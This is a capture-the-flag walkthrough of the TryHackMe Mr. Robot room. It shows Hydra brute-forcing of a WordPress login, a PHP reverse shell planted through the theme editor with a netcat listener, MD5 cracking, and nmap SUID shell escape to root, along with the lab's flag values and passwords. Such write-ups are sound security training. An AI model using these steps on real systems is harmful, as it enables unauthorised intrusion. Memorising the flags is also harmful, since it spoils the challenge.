# Mr. Robot CTF 

> hello, friend.

A complete walkthrough of the Mr. Robot CTF room on TryHackMe.

This challenge is inspired by the TV show *Mr. Robot*, and it's a pretty fun mix of web enumeration, WordPress, password cracking, and Linux privilege escalation.

The goal is to find all three hidden keys and eventually get root access to the machine.

Here's how I approached it, what I found, the commands I used, and how the whole thing came together.

---

## 🎯 Lab details

| Detail | Value |
|---|---|
| Platform | TryHackMe |
| Room | Mr. Robot CTF |
| Target IP | `10.23.45.234` |
| Attacker OS | Kali Linux |
| Target OS | Linux |
| Difficulty | Beginner / Intermediate |
| Main focus | Web Pentesting & Linux |
| Objective | Find all 3 keys and get root |

## 🧰 Tools used

- Nmap
- Gobuster
- WPScan
- Hydra
- Burp Suite
- Netcat
- John the Ripper
- Curl
- Python
- Kali Linux

---

# 01. Recon — let's see what's running

First things first. Before jumping into the website, I wanted to get a better idea of what I was dealing with.

I started with an Nmap scan to identify open ports, running services, and their versions.

```bash
nmap -sC -sV -Pn 10.23.45.234
```

For a more complete scan, I also checked all TCP ports:

```bash
nmap -p- -T4 -Pn 10.23.45.234 -oN full-scan.txt
```

Once I had the results, I focused on the services that were exposed.

The standard Mr. Robot lab exposes its web application over HTTP and HTTPS. SSH availability can vary with the lab setup, so I checked the actual scan results instead of assuming it was open.

**Why I did this:**

- Find exposed services.
- Identify possible entry points.
- Get an idea of the target's attack surface.
- Decide where to start enumerating.

📸 *Screenshot: Nmap scan results*

---

# 02. Web Enumeration — digging around

The web server was the next thing I wanted to investigate.

I opened the target in my browser:

```text
http://10.23.45.234
```

The website had the Mr. Robot theme, so I started looking for hidden directories, interesting files, and anything that might give me a useful lead.

### Checking robots.txt

One of the first places I checked was `robots.txt`.

```bash
curl http://10.23.45.234/robots.txt
```

And there it was.

The file revealed two interesting entries:

```text
fsocity.dic
key-1-of-3.txt
```

The first one looked like a wordlist, and the second one was clearly one of the flags.

I grabbed the first key:

```bash
curl http://10.23.45.234/key-1-of-3.txt
```

**Key 1:**

```text
073403c8a58a1f80d943455fb30724b9
```

<details>
<summary>🔑 Key 1 — reveal</summary>

`073403c8a58a1f80d943455fb30724b9`

</details>

I also downloaded the wordlist:

```bash
wget http://10.23.45.234/fsocity.dic
```

This file was going to be useful when I got to the WordPress login page.

### Directory enumeration

Next, I used Gobuster to look for more hidden paths.

```bash
gobuster dir \
-u http://10.23.45.234 \
-w /usr/share/wordlists/dirb/common.txt \
-x php,txt,html
```

A few paths worth checking were:

```text
/robots.txt
/license
/wp-admin/
/wp-login.php
/wp-content/
/readme
```

The WordPress login page and the license page caught my attention.

Time to dig a little deeper.

📸 *Screenshot: Gobuster results*

---

# 03. WordPress — finding a way in

The target was running WordPress, which gave me another attack surface to explore.

I opened the login page:

```text
http://10.23.45.234/wp-login.php
```

I already had the `fsocity.dic` file from the previous step, so I decided to investigate whether it could help identify a valid WordPress username.

### Finding a username

I used Hydra to test usernames from the wordlist against the login form, using a fixed password and observing the application's response.

```bash
hydra -L fsocity.dic -p password 10.23.45.234 \
http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log In:Invalid username"
```

The response helped identify a valid username:

```text
Elliot
```

Now I had a username, but I still needed the password.

### Checking the license page

I went back to the Gobuster results and checked:

```text
http://10.23.45.234/license
```

At first glance, the page didn't look particularly useful.

But inspecting the page source revealed some hidden text:

```text
do you want a password or something?
ZWxsaW90OkVSMjgtMDY1Mgo=
```

That string looked like Base64.

I copied it into my terminal and decoded it:

```bash
echo "ZWxsaW90OkVSMjgtMDY1Mgo=" | base64 -d
```

The output was:

```text
elliot:ER28-0652
```

There we go. Credentials found.

### WordPress credentials

```text
Username: elliot
Password: ER28-0652
```

I used these credentials to log into the WordPress dashboard:

```text
http://10.23.45.234/wp-admin/
```

And I was in.

📸 *Screenshot: WordPress dashboard*

---

# 04. Initial Access — getting a shell

Having WordPress admin access opened up another interesting possibility.

I looked into the WordPress Theme Editor.

Since administrators can modify PHP theme files, a poorly secured installation can allow PHP code execution through an edited theme file.

For this lab, I used a PHP reverse shell.

### Setting up the listener

Before triggering the payload, I needed a listener on my Kali machine.

First, I checked my VPN interface IP:

```bash
ip -br addr show tun0
```

Then I started Netcat:

```bash
nc -lvnp 4444
```

### Preparing the reverse shell

I used the PHP reverse shell from PentestMonkey.

Repository:

https://github.com/pentestmonkey/php-reverse-shell

I edited the payload configuration and replaced the default connection details with:

```text
IP: YOUR_KALI_TUN0_IP
PORT: 4444
```

The attacker's VPN IP is important here. The target needs to be able to reach that address over the lab network.

### Triggering the payload

Inside WordPress:

1. Opened the Appearance section.
2. Went to the Theme File Editor.
3. Located a PHP theme file.
4. Used a suitable theme file for the reverse-shell payload.
5. Saved the changes.
6. Triggered the modified PHP file through the browser.

For example, if using the theme's `404.php` file:

```text
http://10.23.45.234/wp-content/themes/THEME_NAME/404.php
```

If the connection works, Netcat should receive a shell.

### Checking the connection

Once the shell connected, I checked the current user:

```bash
whoami
id
hostname
pwd
```

In the standard challenge, the initial shell runs as:

```text
daemon
```

That's a low-privileged account, but it's enough to start exploring the machine.

### Making the shell easier to use

The initial reverse shell may not have a proper terminal.

I upgraded it with Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

Now I had a more comfortable shell to work with.

📸 *Screenshot: Reverse shell connection*

---

# 05. Local Enumeration — finding the robot user

With initial access sorted, I started looking around the filesystem.

I checked the home directory:

```bash
cd /home
ls -la
```

There was an interesting directory:

```text
robot
```

I went inside:

```bash
cd /home/robot
ls -la
```

Two files immediately caught my attention:

```text
key-2-of-3.txt
password.raw-md5
```

I tried reading the second key:

```bash
cat key-2-of-3.txt
```

But got:

```text
Permission denied
```

That made sense. The file belonged to the `robot` user, and my current account was `daemon`.

However, I could read the other file.

### Finding the password hash

```bash
cat password.raw-md5
```

The output contained:

```text
robot:c3fcd3d76192e4007dfb496cca67e13f
```

The filename was already giving away a hint.

It was an MD5 password hash.

Time to crack it.

---

# 06. Password Cracking — meeting robot

I copied the hash into a file on my Kali machine.

```bash
echo "c3fcd3d76192e4007dfb496cca67e13f" > hash.txt
```

Then I used John the Ripper with the RockYou wordlist:

```bash
john --format=Raw-MD5 \
--wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

To display the recovered password:

```bash
john --show --format=Raw-MD5 hash.txt
```

And there it was:

```text
robot:abcdefghijklmnopqrstuvwxyz
```

Honestly, that was a pretty weak password.

### Switching users

I went back to my shell and switched to the `robot` account:

```bash
su - robot
```

When prompted, I entered:

```text
abcdefghijklmnopqrstuvwxyz
```

Then I checked my identity:

```bash
whoami
id
```

The output confirmed that I was now running as:

```text
robot
```

### Getting Key 2

Now I could finally read the second key:

```bash
cat /home/robot/key-2-of-3.txt
```

**Key 2:**

```text
822c73956184f694993bede3eb39f959
```

<details>
<summary>🔑 Key 2 — reveal</summary>

`822c73956184f694993bede3eb39f959`

</details>

Two down. One more to go.

📸 *Screenshot: Cracked password and robot user access*

---

# 07. Privilege Escalation — going for root

Now came the final part.

I had access as `robot`, but the last key was inside the root directory.

So I needed to figure out how to elevate my privileges.

One of the first things I usually check during Linux privilege escalation is SUID binaries.

These are executables that run with the permissions of their file owner.

A badly configured SUID binary can sometimes give a regular user a path to root.

### Finding SUID binaries

I ran:

```bash
find / -perm -4000 -type f 2>/dev/null
```

The output contained several binaries.

But one entry stood out:

```text
/usr/local/bin/nmap
```

Nmap having SUID permissions was definitely worth investigating.

### Checking the Nmap version

```bash
/usr/local/bin/nmap --version
```

The standard Mr. Robot challenge contains an old Nmap version:

```text
Nmap version 3.81
```

This version still supports the old interactive mode.

That was the interesting part.

### Abusing Nmap interactive mode

I launched Nmap:

```bash
/usr/local/bin/nmap --interactive
```

This opened the interactive prompt:

```text
nmap>
```

Inside the prompt, I used the shell escape:

```text
!sh
```

Then I checked my privileges:

```bash
whoami
id
```

The important thing to verify is the effective user ID:

```text
euid=0(root)
```

That confirmed the privilege escalation worked.

I now had root-level access to the machine.

📸 *Screenshot: SUID Nmap privilege escalation*

---

# 08. The Final Key — root access

With root access, the last key was finally within reach.

I moved into the root directory:

```bash
cd /root
ls -la
```

There it was:

```text
key-3-of-3.txt
```

I read the file:

```bash
cat /root/key-3-of-3.txt
```

**Key 3:**

```text
04787ddef27c3dee1ee161b21670b4e4
```

<details>
<summary>🔑 Key 3 — reveal</summary>

`04787ddef27c3dee1ee161b21670b4e4`

</details>

And that's all three keys. Root access achieved.

---

# 🏁 Final Results

| Key | Where I found it | Result |
|---|---|---|
| Key 1 | `/key-1-of-3.txt` | Captured |
| Key 2 | `/home/robot/key-2-of-3.txt` | Captured |
| Key 3 | `/root/key-3-of-3.txt` | Captured |

### The full attack chain

```text
Nmap Recon
    |
    v
Web Enumeration
    |
    v
robots.txt
    |
    +----> Key 1
    |
    +----> fsocity.dic
              |
              v
       WordPress Enumeration
              |
              v
       Credential Discovery
              |
              v
       WordPress Admin Access
              |
              v
       PHP Reverse Shell
              |
              v
          daemon
              |
              v
       MD5 Hash Cracking
              |
              v
           robot
              |
              v
       SUID Nmap Exploit
              |
              v
            root
              |
              v
           Key 3
```

---

# 🧠 What I took away from this room

This was a fun challenge because it showed how a bunch of small security issues can come together to compromise an entire machine.

A few things I learned and got more comfortable with:

- Checking `robots.txt` can reveal way more than you'd expect.
- Publicly exposed files can leak useful information.
- Base64 is encoding, not encryption.
- WordPress admin access can become a serious security issue when PHP theme editing is available.
- Weak passwords and outdated hashing algorithms make credential recovery easy.
- Linux enumeration is just as important as initial exploitation.
- SUID binaries are always worth checking.
- Old software can have features that create serious security risks when combined with bad permissions.

The biggest takeaway for me was that enumeration matters. Every little detail can lead to the next step.

---

## 🔐 A few security takeaways

If this were a real system, these are the things I'd recommend fixing:

- Remove sensitive files from public web directories.
- Never expose password hashes or credential backups.
- Use strong password hashing algorithms such as Argon2id or bcrypt.
- Disable WordPress theme and plugin editing for regular admin sessions where possible.
- Keep WordPress, plugins, and themes updated.
- Remove unnecessary SUID permissions.
- Keep privileged binaries updated and properly configured.
- Apply least-privilege permissions across the system.

---

## Final thoughts

Mr. Robot was a solid hands-on lab.

It gave me a chance to work through the full process — starting with basic reconnaissance, moving into web application testing, getting an initial shell, cracking a password, and finally escalating privileges.

Definitely one worth keeping in the lab collection.

**Another box down. More to learn.** 🤖

---

*hello, friend. fsociety forever.*

### Disclaimer

This writeup is for educational purposes. All techniques described here are intended for authorized CTF environments, security labs, and systems where explicit permission has been granted.

